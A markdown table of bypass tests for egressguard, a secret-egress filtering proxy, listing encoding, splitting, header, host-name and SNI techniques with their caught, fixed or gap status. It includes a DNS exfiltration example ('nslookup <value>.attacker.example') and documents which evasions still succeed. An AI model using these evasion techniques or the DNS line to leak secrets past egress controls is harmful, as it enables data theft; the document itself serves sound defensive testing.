# Bypass tests

`tests/test_bypass.py` tries to get a fake secret past egressguard. Each row is one technique: **caught** means a
test proves egressguard stops it; **fixed** means the suite found it getting through and it was fixed, with the
test written first; **gap** means it still gets through, the limit is documented, and the test is marked as an
expected failure (`xfail(strict=True)`), so it turns red if the gap is ever closed and this table must change.
Values split into parts are tested in `tests/test_split.py`.

Run them with `python -m pytest tests/test_bypass.py tests/test_split.py -rxX`.

## Content and encodings

| Technique | Result | Test |
|---|---|---|
| Key inside JSON, punctuation, `export` lines | caught | `test_caught_in_plain_and_simple_encodings` |
| Email in upper case or as `%40` | caught | same |
| Registered value URL-encoded (`%20` or `+`) | caught | `test_registered_secret_url_encoded_is_caught` |
| Base64 or URL-safe base64 value in the body, URL or a header | **fixed** in 0.4.4: each base64 run that decodes to text is scanned as well | `test_encoded_secret_is_blocked` |
| Double URL-encoding (`%2540`), up to three layers | **fixed** in 0.4.4 | same |
| Value written with JSON escapes (`\u0040` for `@`, `\u0041KIA...`) | **fixed** in 0.4.4 | same |
| Registered value with its case changed, plain or base64-encoded | **fixed** (unreleased): registered values match in any case | `test_registered_secret_with_changed_case_is_caught`, `test_changed_case_is_blocked_by_the_proxy` |
| AWS key ID in lower case | **fixed** (unreleased) | `test_lowercased_aws_key_is_caught` |

## Values split into parts

All rows are new since 0.4.4 (unreleased). A match needs whole fields that fit together exactly, and it blocks the
request.

| Technique | Result | Test |
|---|---|---|
| Registered value split over headers, cookies, path, query, JSON, form or text fields of one request, in any order | **fixed** | `test_registered_value_split_in_one_request_is_blocked` |
| Registered value split across requests, in any order, also to different hosts | **fixed**: the request that would complete it is blocked; the earlier parts have already left | `test_registered_value_split_across_requests_blocks_the_last_part` |
| AWS, GitHub, OpenAI or Stripe key split over consecutive fields of one request | **fixed** (Anthropic keys use the same check, without a test of their own) | `test_known_key_format_split_in_consecutive_fields_is_blocked` |
| AWS key ID or classic GitHub token split in two, first part first, across requests | **fixed** | `test_fixed_length_key_split_across_two_requests_is_blocked` |
| Parts that are also changed: reversed, hex, or with a label attached (`1-...`) | **gap** | `test_gap_split_across_requests` |
| Parts of 3 characters or fewer | **gap** | same |
| Registered value made of words, without a run of 8 or more letters and digits mixed, or shorter than 12 characters | **gap** (by design: ordinary fields assemble such values by chance) | same |
| Unregistered key of variable length (Anthropic, OpenAI, Stripe), or any unregistered key in three or more parts, across requests | **gap**: register the value in `.env` or the environment to cover it | same |
| WebSocket messages and raw TCP | **gap**: each message is scanned on its own | (not tested) |

Ordinary traffic that resembles parts (a word next to a year, a URL next to a path, `"ASIA"` next to a code) is
forwarded: `test_ordinary_values_that_resemble_parts_are_forwarded`,
`test_ordinary_neighbouring_fields_are_forwarded`.

No content check can close the remaining gaps in general: code that can rewrite a value freely can always find a
form that is not recognised.

## Bodies and transport

| Technique | Result | Test |
|---|---|---|
| gzip or brotli body | caught | `test_gzip_body_is_scanned`, `test_brotli_body_is_decoded_and_blocked` |
| gzip inside gzip (`Content-Encoding: gzip, gzip`) | **fixed**: was forwarded uninspected, now blocked | `test_gzip_inside_gzip_is_not_forwarded` |
| Unknown `Content-Encoding` | **fixed**: was forwarded uninspected, now blocked | `test_body_in_an_unknown_content_encoding_is_not_forwarded` |
| UTF-16 byte-order mark in front of ASCII text | **fixed**: the body decoded as UTF-16 hid the key, now the bytes are scanned too and the request is blocked | `test_a_byte_order_mark_does_not_hide_a_key`, `test_redaction_in_binary_body_is_blocked` |
| Multipart file upload | caught | `test_multipart_upload_is_inspected` |
| Chunked body, key split across chunks | caught | `test_chunked_body_is_inspected` |
| 8 MB body with the key at the end | caught | `test_large_body_with_key_at_the_end` |

## Request parts outside the URL, header values and body

Found by sending raw HTTP/1.1 and HTTP/2 through the proxy to a server that records every byte (0.4.2). Each was
fixed in 0.4.3 with the test written first. A value found in one of these parts blocks the request, since it
cannot be redacted in place. 0.4.4 adds the decoded copies listed below.

| Technique | Result | Test |
|---|---|---|
| Value in a header **name** (`X-<token>: 1`), HTTP/1.1 and HTTP/2 | **fixed**: header names were not scanned | `test_secret_in_a_header_name_is_blocked` |
| Value as the HTTP **method** (`AKIA... /x HTTP/1.1`) | **fixed**: the method was not scanned | `test_secret_as_the_method_is_blocked` |
| Value in an HTTP/2 request **trailer** | **fixed**: trailers were not scanned | `test_secret_in_a_request_trailer_is_blocked` |
| **Percent-encoded** value in the URL, a header value or a form body (`%41KIA...`, a token fully `%`-encoded) | **fixed**: key formats and registered values were matched on the encoded text only; a decoded copy is now scanned too | `test_percent_encoded_secret_is_blocked` |
| `%40` email in the URL | caught, still **redacted** rather than blocked | `test_percent_encoded_email_is_still_redacted_not_blocked` |
| Value as the **host name** the proxy connects to, with a harmless `Host` header (CONNECT or plain HTTP) | **fixed**: the request was forwarded and the proxy's DNS lookup sent the value out; it is now blocked before any lookup. Only blocking rules apply to host names | `test_secret_as_the_target_host_name_is_not_resolved` |
| HTTP/1.1 chunked trailers | not sent: mitmproxy stalls on them before the request completes | (probe only) |
| UTF-7 (`+AEA-` for `@`) with no charset declared, JSON `\u002e` escape | **fixed** in 0.4.4: decoded copies are scanned | `test_encoded_secret_is_blocked` |
| Percent-encoded value in a JSON or text body | **fixed** in 0.4.4: before, only form bodies were decoded | same |
| UTF-7 body with `charset=utf-7` declared | caught: read as text and redacted in place | `test_declared_utf7_body_is_decoded_and_redacted` |
| A plain email next to a base64 copy of another | **fixed** in 0.4.4: redacting the first no longer hides the second; blocked | `test_raw_email_redacted_but_base64_copy_of_another_blocks` |
| Base64 images, hex hashes, harmless percent-encoding and JSON escapes | forwarded unchanged | `test_harmless_encoded_content_is_forwarded` |

## Passthrough and allowlist

| Technique | Result | Test |
|---|---|---|
| Connect to any host while claiming a model host's name in TLS (SNI) | **fixed**: mitmproxy's `ignore_hosts` also matches the SNI and the `Host` header, so this opened an uninspected tunnel; egressguard now decides passthrough from the connection address only | `test_claiming_a_passthrough_name_does_not_open_an_uninspected_tunnel` |
| Real passthrough still undecrypted | caught (still works) | `test_real_passthrough_still_works` |
| Look-alike hosts (`api.model.test.evil.test`, `evil-api.model.test`, IP literal), case and trailing dot | caught | `test_passthrough_and_allowlist_host_matching` |
| `Host` header naming an allowlisted host | caught | `test_spoofed_host_header_does_not_unlock_allowlist` (test_actions.py) |

## Fail closed and robustness

| Technique | Result | Test |
|---|---|---|
| Proxy stopped mid-session | caught: requests fail, nothing goes direct | `test_requests_fail_when_the_proxy_is_gone` |
| Inputs built to make the regexes slow (long domains, repeated prefixes, 400 KB tokens) | caught: each scans in under 2 s | `test_adversarial_input_is_scanned_quickly` |
| Inputs built to make the decoders slow (base64 full of `+`, long runs, layered `%25`, many escapes) | caught: each decodes in under 0.5 s | `test_adversarial_input_is_decoded_quickly` |
| 1,000 registered values against a 1 MB body | **fixed**: took 2.2 s, now 0.2 s (values matched as a prefix tree) | `test_many_registered_secrets_on_a_large_body` |
| 200 random registered values: found, removed by redaction, never in the log | caught | `test_random_registered_secrets_are_found_redacted_and_never_logged` |

## Exits the proxy cannot see (documented, not testable offline)

egressguard sees only traffic sent through `HTTPS_PROXY`. These leave the machine without passing through it:

- **DNS**: a value in a hostname (`nslookup <value>.attacker.example`) is sent by the resolver, not over HTTP.
- **Non-HTTP protocols** started directly: git over SSH, raw sockets, other ports.
- **Clients that ignore the proxy variables**, or a child process that clears them; on Windows, PowerShell 5.1's
  `Invoke-WebRequest` ignores `HTTPS_PROXY`.
- **Certificate pinning** makes a client fail rather than leak, which is safe but breaks it.

Closing these needs OS-level egress control (a firewall or container network policy). egressguard is a
content check for the traffic that does go through it, not enforcement.
